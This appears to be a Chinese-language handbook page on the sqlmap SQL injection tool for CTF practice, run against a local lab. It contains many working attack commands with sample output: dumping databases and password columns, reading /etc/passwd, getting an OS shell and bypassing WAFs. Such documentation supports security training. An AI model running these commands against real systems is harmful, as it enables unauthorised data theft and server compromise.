---
aliases:
  - "/knowledge/00-handbook/tool/sqlmap/"
---
# sqlmap

本文档按 Kali 上 `sqlmap -hh` 的实际输出整理（实测版本 **1.10.3#stable**），目标是覆盖常用选项和真实用法，不是参数大全。文中所有示例命令和返回结果都在本地 PHP + MariaDB 靶场上跑通过。

## 工具定位

sqlmap 是自动化 SQL 注入检测与利用工具。它负责：判断注入点、识别后端数据库类型、枚举库表结构、拖数据、读文件、执行系统命令。

CTF 里的典型用法是：抓到一个可疑参数或一个完整请求包，丢给 sqlmap 确认注入并快速把数据拖出来。它擅长的是标准注入的自动化，不擅长需要业务理解的逻辑漏洞——那种还是要手工。

## 基本语法

```bash
sqlmap [选项]
```

至少要用 `-u`、`-r`、`-l`、`-m`、`-d`、`-g`、`-c` 中的一个指定目标。

## 目标指定

- `-u URL`：直接给带参数的 URL，例如 `-u "http://target/item.php?id=1"`
- `-r 文件`：从文件读取完整 HTTP 请求（**最常用**，Burp 里右键 Save item 或是 Copy to file）
- `-l 日志`：从 Burp / WebScarab 的代理日志文件里解析目标
- `-m 文件`：从文本文件读取多个目标批量扫描
- `-d 连接串`：直连数据库，不做注入，例如 `-d "mysql://user:pass@10.0.0.1:3306/db"`
- `-g DORK`：把 Google dork 的结果当目标
- `-c 配置`：从 INI 配置文件加载选项

### 关于 -r

`-r` 是整个工具最值钱的入口。它把请求原样发出去，所以：

- 能带 Cookie、Token、Referer、自定义 Header
- 能测 POST 表单、JSON、XML
- 能绕过前端校验——因为压根不走前端
- 登录后的功能点也能测

请求文件格式就是原始 HTTP 报文，第一行 `POST /path HTTP/1.1`，然后 Header，空一行，然后 Body：

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8899
User-Agent: Mozilla/5.0 (X11; Linux x86_64)
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=abc123

uname=admin&passwd=admin
```

`Content-Length` 写不写都行，sqlmap 会自己纠正。

## 请求定制

- `-A UA` / `--user-agent=UA`：指定 User-Agent
- `-H 头` / `--header=头`：加一个额外 Header，例如 `-H "X-Forwarded-For: 127.0.0.1"`
- `--headers=头`：加多个 Header，用 `\n` 分隔
- `--method=方法`：强制 HTTP 方法，例如 `PUT`
- `--data=数据`：POST 数据，例如 `--data="id=1"`
- `--param-del=字符`：参数分隔符，默认 `&`
- `--cookie=Cookie`：Cookie 值
- `--cookie-del=字符`：Cookie 分隔符，默认 `;`
- `--load-cookies=文件`：加载 Netscape/wget 格式的 Cookie 文件
- `--drop-set-cookie`：忽略响应里的 Set-Cookie
- `--mobile`：伪装手机 UA
- `--random-agent`：每次随机 UA
- `--referer=值`：指定 Referer
- `--host=值`：指定 Host 头
- `--auth-type=类型`：HTTP 认证类型（Basic / Digest / Bearer）
- `--auth-cred=凭证`：认证凭证，格式 `用户名:密码`
- `--auth-file=文件`：PEM 证书/私钥文件
- `--proxy=代理`：走代理，例如 `--proxy=http://127.0.0.1:8080`
- `--proxy-cred=凭证`：代理认证
- `--proxy-file=文件`：代理列表
- `--proxy-freq=次数`：每多少次请求换一个代理
- `--ignore-proxy`：忽略系统代理
- `--ignore-redirects`：不跟随重定向
- `--ignore-timeouts`：忽略连接超时
- `--force-ssl`：强制 HTTPS
- `--chunked`：使用 chunked 传输编码
- `--hpp`：HTTP 参数污染
- `--csrf-token=参数名`：带反 CSRF token 的参数名
- `--csrf-url=URL`：去哪个页面取 token
- `--eval=代码`：发请求前先执行一段 Python，用来算签名，例如
  ```bash
  --eval="import hashlib;sign=hashlib.md5(id.encode()).hexdigest()"
  ```
- `--delay=秒`：每个请求之间的间隔
- `--timeout=秒`：超时时间，默认 30
- `--retries=次数`：超时重试次数，默认 3
- `--safe-url=URL`：频繁访问的安全 URL，防止 session 掉线
- `--safe-freq=次数`：每多少次注入请求访问一次 safe-url
- `--abort-code=状态码`：碰到指定 HTTP 状态码就放弃
- `--ignore-code=状态码`：忽略指定状态码

## 注入点控制

- `-p 参数`：只测指定参数，例如 `-p id` 或 `-p "id,uid"`
- `--skip=参数`：跳过指定参数
- `--skip-static`：跳过看起来不像动态的参数
- `--param-exclude=正则`：按正则排除参数，例如 `--param-exclude="sess|token"`
- `--param-filter=位置`：按位置筛选可测参数，例如 `--param-filter=POST`
- `--dbms=类型`：直接指定后端数据库，跳过识别，例如 `--dbms=mysql`
- `--dbms-cred=凭证`：数据库账号密码，格式 `用户:密码`
- `--os=系统`：指定后端操作系统，例如 `--os=linux`
- `--prefix=前缀` / `--suffix=后缀`：手工给 payload 加前后缀，用于闭合引号、括号等特殊上下文
- `--tamper=脚本`：加载 tamper 脚本做变形，绕 WAF 用
- `--invalid-bignum`：用大数字使原值失效
- `--invalid-logical`：用逻辑运算使原值失效
- `--invalid-string`：用随机字符串使原值失效
- `--no-cast` / `--no-escape`：关闭类型转换 / 字符串转义

## 检测调优

自动化判断"真/假"靠的是对比页面。页面差异不明显时这几个参数很关键：

- `--string=字符串`：响应里出现这个字符串判定为真
- `--not-string=字符串`：响应里出现这个字符串判定为假
- `--regexp=正则`：用正则匹配判定为真
- `--code=状态码`：用 HTTP 状态码判定为真
- `--text-only`：只比较页面文本，忽略 HTML 结构
- `--titles`：只比较页面标题
- `--smart`：只在启发式判断可能有问题时才做完整测试
- `--level=1-5`：测试的广度，默认 1
- `--risk=1-3`：payload 的危险程度，默认 1

`--level` 和 `--risk` 是配套的。默认 `--level=1` 只测 GET/POST 参数，`--level=2` 开始测 Cookie，`--level=3` 开始测 User-Agent、Referer，值越大测的 payload 越多也越慢。`--risk=2` 会加时间盲注类的大量测试，`--risk=3` 会加 `OR` 型 payload——这类 payload 有改数据的风险，对线上库慎用。

## 注入技术选择

`--technique` 用字母组合指定允许的技术，默认 `BEUSTQ`：

- `B`：Boolean-based blind，布尔盲注
- `E`：Error-based，报错注入
- `U`：Union query-based，联合查询
- `S`：Stacked queries，堆叠查询
- `T`：Time-based blind，时间盲注
- `Q`：Inline queries，内联查询

实际意义：CTF 里页面有明显回显时，`--technique=U` 能快好几倍；只有时间差可用时，`--technique=T`。堆叠查询 `S` 是 `--os-shell`、`--sql-shell` 的前提，MySQL 的 PHP 驱动一般支持。

相关：

- `--time-sec=秒`：时间盲注的延迟秒数，默认 5。网络慢可以调大，太快容易误判
- `--union-cols=范围`：指定测试的列数范围，例如 `--union-cols=1-20`
- `--union-char=字符`：UNION 猜列数用的填充字符
- `--union-from=表`：UNION 里 FROM 用的表
- `--dns-domain=域名`：DNS 外带注入的域名
- `--second-url=URL`：二次注入时，去哪看结果
- `--second-req=文件`：从文件加载二次注入的请求

## 信息收集与枚举

先用这些确认身份和环境：

- `-b` / `--banner`：数据库 Banner（版本信息）
- `--current-user`：当前数据库用户
- `--current-db`：当前数据库名
- `--hostname`：数据库服务器主机名
- `--is-dba`：当前用户是否 DBA
- `-f` / `--fingerprint`：详细的数据库版本指纹
- `-a` / `--all`：把上面所有能拿的全拿一遍

再看用户和权限：

- `--users`：所有数据库用户
- `--passwords`：用户密码哈希
- `--privileges`：用户权限
- `--roles`：用户角色
- `-U 用户名`：只看指定用户

然后按 库 → 表 → 字段 → 数据 逐层往下：

- `--dbs`：列出所有数据库
- `--tables`：列出表
- `--columns`：列出字段
- `--schema`：一次性把整个库结构导出来
- `--count`：统计行数
- `--dump`：把数据拖出来
- `--dump-all`：把所有库所有表全拖出来（很慢，慎用）
- `-D 库名`：指定数据库
- `-T 表名`：指定表
- `-C 字段列表`：指定字段，例如 `-C username,password`
- `-X 排除项`：排除某些库/表/字段
- `--exclude-sysdbs`：排除系统库（注意：这个只对 `--tables` 和 `--dump-all` 生效，`--dbs` 还是会列出系统库）
- `--where=条件`：dump 时加 WHERE 条件，例如 `--where="id=1"`
- `--start=行号` / `--stop=行号`：只取指定范围的行
- `--first=字符位置` / `--last=字符位置`：只取字符串的指定字符区间
- `--search`：按名字搜库/表/字段，例如 `--search -C password`
- `--comments`：顺便找注释
- `--pivot-column=字段`：指定透视列

执行 SQL：

- `--sql-query=语句`：直接执行一条 SQL，例如 `--sql-query="select @@version"`
- `--sql-shell`：交互式 SQL shell
- `--sql-file=文件`：从文件执行多条 SQL

## 文件系统访问

- `--file-read=路径`：读后端服务器上的文件
- `--file-write=本地文件`：把本地文件写上去
- `--file-dest=远程路径`：写到远端哪个绝对路径

CTF 里 `--file-read` 是高频操作，读 `/flag`、`/etc/passwd`、源码都很直接。前提是数据库进程有对应文件权限，且当前用户有 `FILE` 权限（MySQL）。

## 操作系统访问

- `--os-cmd=命令`：执行一条系统命令
- `--os-shell`：交互式系统 shell
- `--os-pwn`：反弹 shell / Meterpreter / VNC（OOB）
- `--os-smbrelay`：一键 SMB relay
- `--os-bof`：存储过程缓冲区溢出利用
- `--priv-esc`：数据库进程提权
- `--msf-path=路径`：Metasploit 的安装路径
- `--tmp-path=路径`：远端临时文件目录

`--os-shell` 依赖堆叠查询和文件写入权限，很多加固环境会失败。

## Windows 注册表

- `--reg-read`：读注册表键值
- `--reg-add`：写注册表键值
- `--reg-del`：删注册表键值
- `--reg-key=键`、`--reg-value=值`、`--reg-data=数据`、`--reg-type=类型`：配套参数

只在后端是 Windows 且有相应权限时可用。

## 性能、会话与输出

提速：

- `-o`：打开所有优化开关
- `--threads=数量`：并发线程，默认 1。盲注时调到 4-10 明显提速，但太大容易把目标打挂
- `--keep-alive`：保持长连接
- `--predict-output`：预测常见查询结果（和 `--threads` 互斥）
- `--null-connection`：不发正文只取长度
- `--time-limit=秒`：总时间上限

会话控制：

- `--batch`：所有交互都用默认答案，**脚本化和跑长任务必加**
- `--flush-session`：清掉这个目标的会话缓存，重新测
- `--fresh-queries`：忽略缓存里的查询结果，重新查
- `-s 文件`：加载之前存的会话 sqlite 文件
- `--offline`：离线模式，只用会话数据
- `--purge`：清空整个 sqlmap 数据目录

输出与调试：

- `-v 0-6`：详细程度，默认 1；`-v 3` 能看到实际发的 payload，排错很有用
- `-t 文件`：把全部 HTTP 流量记到文本文件
- `--output-dir=目录`：自定义输出目录
- `--dump-file=文件`：拖出来的数据存到指定文件
- `--dump-format=格式`：`CSV`（默认）/ `HTML` / `SQLITE`
- `--parse-errors`：把响应里的数据库报错解析出来
- `--answers=答案`：预设交互答案，例如 `--answers="quit=N,follow=N"`
- `--eta`：显示预计剩余时间
- `--hex`：取数据时用十六进制，避免编码问题

默认结果位置（Kali）：

```
~/.local/share/sqlmap/output/<目标主机>/
```

里面有 `log`（完整日志）、`session.sqlite`（会话缓存）、`dump/`（拖出来的数据）。

## tamper 脚本（绕 WAF）

`--tamper` 加载变形脚本，Kali 上自带 71 个，路径 `/usr/share/sqlmap/tamper/`。用 `sqlmap --list-tampers` 看全量。

常用的几个：

- `space2comment`：空格替换成 `/**/`
- `space2plus`：空格替换成 `+`
- `space2randomblank`：空格替换成随机空白字符
- `space2mysqlblank`：MySQL 专用空格替换
- `randomcase`：关键字随机大小写，例如 `SeLeCt`
- `randomcomments`：关键字里随机插入注释
- `charencode`：整体 URL 编码
- `chardoubleencode`：双重 URL 编码
- `charunicodeencode`：Unicode URL 编码
- `base64encode`：整个 payload 做 Base64
- `apostrophemask`：单引号换成全角单引号（UTF-8）
- `apostrophenullencode`：单引号换成非法双字节编码
- `equaltolike`：`=` 换成 `LIKE`
- `between`：`>` 换成 `NOT BETWEEN`
- `modsecurityversioned`：绕过 ModSecurity
- `modsecurityzeroversioned`：ModSecurity 版本注释绕过
- `versionedkeywords`：给每个关键字加版本注释
- `halfversionedmorekeywords`：部分关键字加版本注释
- `unionalltounion`：`UNION ALL` 换成 `UNION`
- `percentage`：在 payload 里插入 `%`
- `plus2concat`：`+` 换成 `CONCAT()`
- `sp_password`：附加 `sp_password`（针对 MSSQL 日志）
- `xforwardedfor`：把 payload 塞进 `X-Forwarded-For` 头
- `varnish`：针对 Varnish 缓存
- `luanginx` / `luanginxmore`：针对 Lua-Nginx 型 WAF（如 Cloudflare）

可以串联，多个用逗号分隔，会按顺序依次处理：

```bash
--tamper=space2comment,between,randomcase
```

## 常用例子

### 1. 最简 GET 注入

```bash
sqlmap -u "http://target/item.php?id=1" --batch
```

sqlmap 会自己找参数、判断注入、识别数据库类型。看到 `Parameter: id (GET)` 和 `Type:` 就说明命中了。

实测输出片段：

```
[INFO] GET parameter 'id' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable
[INFO] GET parameter 'id' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
```

### 2. 只看库名和当前环境

```bash
sqlmap -u "http://target/item.php?id=1" --batch --banner --current-user --current-db --hostname
```

实测输出：

```
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
banner: '11.8.6-MariaDB-4 from Debian'
current user: 'root@localhost'
current database: 'ctf_demo'
hostname: 'kali'
```

### 3. 从 Burp 保存的请求包打 POST 登录框

```bash
sqlmap -r login.txt --batch
```

`login.txt` 就是 Burp 里 Save 下来的原始请求。这是 CTF 里最可靠的方式——Cookie、Token、Header 全都原样带上。

如果只想测某个参数，用 `-p` 点名，避免把整个包测一遍浪费时间：

```bash
sqlmap -r login.txt -p uname --batch
```

### 4. 直接给 POST 数据

```bash
sqlmap -u "http://target/login.php" --data="uname=admin&passwd=1" --batch
```

带 Cookie 和 UA：

```bash
sqlmap -u "http://target/user.php?id=1" \
  --cookie="PHPSESSID=abc123; role=user" \
  --user-agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  --batch
```

### 5. 爆库 → 爆表 → 爆字段 → 拖数据

```bash
# 先看有哪些库
sqlmap -u "http://target/item.php?id=1" --batch --dbs

# 看指定库里的表
sqlmap -u "http://target/item.php?id=1" --batch -D ctf_demo --tables

# 看指定表的字段
sqlmap -u "http://target/item.php?id=1" --batch -D ctf_demo -T users --columns

# 只拖关心的字段
sqlmap -u "http://target/item.php?id=1" --batch -D ctf_demo -T users -C username,password --dump
```

实测输出：

```
available databases [5]:
[*] ctf_demo
[*] information_schema
[*] mysql
[*] performance_schema
[*] sys
```

```
Database: ctf_demo
[2 tables]
+---------+
| secrets |
| users   |
+---------+
```

```
Table: users
[4 columns]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| email    | varchar(128) |
| id       | int(11)      |
| password | varchar(64)  |
| username | varchar(64)  |
+----------+--------------+
```

```
Table: users
[3 entries]
+-------------+--------------+
| username    | password     |
+-------------+--------------+
| admin       | admin@123    |
| flag_holder | S3cr3t_P@ss! |
| guest       | guest123     |
+-------------+--------------+
```

一次拿到完整结构：

```bash
sqlmap -u "http://target/item.php?id=1" --batch -D ctf_demo --schema
```

### 6. 直接执行 SQL

```bash
sqlmap -u "http://target/item.php?id=1" --batch --sql-query="select * from ctf_demo.secrets"
sqlmap -u "http://target/item.php?id=1" --batch --sql-shell
```

### 7. 读服务器文件（读 flag 常用）

```bash
sqlmap -u "http://target/item.php?id=1" --batch --file-read="/flag"
sqlmap -u "http://target/item.php?id=1" --batch --file-read="/etc/passwd"
```

文件会存到输出目录，同时终端会打印内容。

### 8. 拖全库（数据量小的时候用）

```bash
sqlmap -u "http://target/item.php?id=1" --batch --dump-all --exclude-sysdbs
```

注意 `--exclude-sysdbs` 只影响 `--dump-all` 和 `--tables` 的表枚举，系统库该出现还是会出现在 `--dbs` 里。

### 9. 加大测试深度

默认测不出来的时候：

```bash
sqlmap -u "http://target/item.php?id=1" --batch --level=3 --risk=2
```

值越大越慢、请求越多。`--risk=3` 会带 `OR` 型 payload，可能修改数据，线上环境别用。

### 10. 只测某类技术，提速

页面有回显优先用 UNION：

```bash
sqlmap -u "http://target/item.php?id=1" --batch --technique=U --union-cols=1-10
```

只能靠时间差：

```bash
sqlmap -u "http://target/item.php?id=1" --batch --technique=T --time-sec=3 --threads=8
```

### 11. 绕 WAF

```bash
sqlmap -u "http://target/item.php?id=1" --batch --tamper=space2comment,between,randomcase --random-agent
```

被拦得厉害时叠加档位和 UA 轮换：

```bash
sqlmap -u "http://target/item.php?id=1" --batch \
  --tamper=space2comment,apostrophemask,chardoubleencode \
  --random-agent --delay=1 --timeout=20 --retries=2
```

### 12. 自动测页面上的所有表单

```bash
sqlmap -u "http://target/login.php" --forms --batch
```

sqlmap 会解析页面里的 `<form>`，逐个提交测试。

### 13. 二次注入

```bash
sqlmap -r insert.txt --second-url="http://target/profile.php" --batch
```

`insert.txt` 是写入点，`--second-url` 是结果回显的地方。

### 14. 批量扫多个目标

```bash
sqlmap -m targets.txt --batch
```

`targets.txt` 一行一个 URL。

### 15. 拿到系统 shell

```bash
sqlmap -u "http://target/item.php?id=1" --batch --os-shell
sqlmap -u "http://target/item.php?id=1" --batch --os-cmd="id; uname -a"
```

### 16. 从代理日志里批量解析目标

```bash
sqlmap -l burp.log --batch
```

## 实用技巧与常见坑

- **`--batch` 基本必加。** 不加会卡在 `[Y/n]` 交互上，脚本化直接死住。
- **先 `-r` 再考虑 `-u`。** 有完整请求包时优先 `-r`，能少踩一堆认证和编码的坑。
- **`-v 3` 看实发 payload。** 测不出来时用它确认自己的 `--prefix` / `--suffix` 拼对了没。
- **页面差异不明显就上 `--string` / `--not-string`。** 比让 sqlmap 自己对比页面可靠得多，尤其页面里有随机广告、时间戳的时候。
- **`--technique=U` 通常最快。** 有回显的题别让它把盲注全套测完。
- **`--threads` 别开太大。** 盲注 4-10 合适，开到 20 以上容易把目标打挂或者触发限流。
- **时间盲注误判就把 `--time-sec` 调大。** 网络抖动时默认 5 秒容易和正常慢响应混淆。`--disable-stats` 可以关掉统计模型。
- **编码问题用 `--hex` 或 `--encoding=GBK`。** 中文数据拖出来是乱码时先试这两个。
- **会话缓存会坑人。** 改了参数但还是老结果，加 `--flush-session` 重来。
- **注入点在 Cookie / Header 里要提级。** `--level=2` 才测 Cookie，`--level=3` 才测 UA/Referer。也可以直接 `-p "Cookie参数名"`。
- **`--os-shell` 经常失败。** 它依赖堆叠查询 + 文件写权限 + 目录可写，加固过的环境基本不行，别在这上面死磕。
- **`--dump-all` 在 CTF 里通常没必要。** 先 `--dbs` 看一眼，直接点名目标库和表快得多。

## 比赛提示

- 常规节奏：`-r` 或 `-u` 打通 → `--current-db` / `--dbs` → `-D 库 --tables` → `-D 库 -T 表 --columns` → `-C 字段 --dump`。这套流程覆盖大部分 SQL 注入题。
- 想快就直接 `--batch -a`，一把梭所有信息。数据量大的库会很慢，看着不对就 Ctrl+C 换精确路径。
- flag 在文件里而不是数据库里时，直接 `--file-read=/flag`，比想办法拿 shell 快得多。
- 题目明确有 WAF 时，先手工试一两个 payload 确认拦的是关键词还是特征，再针对性选 tamper，比无脑串一堆脚本有效。
- 拖出来的数据、日志都留在 `~/.local/share/sqlmap/output/<host>/`，写 writeup 时可以直接引用。

## 上游项目

- GitHub：https://github.com/sqlmapproject/sqlmap
- 官方 Wiki（用法说明最全）：https://github.com/sqlmapproject/sqlmap/wiki
- 官网：https://sqlmap.org
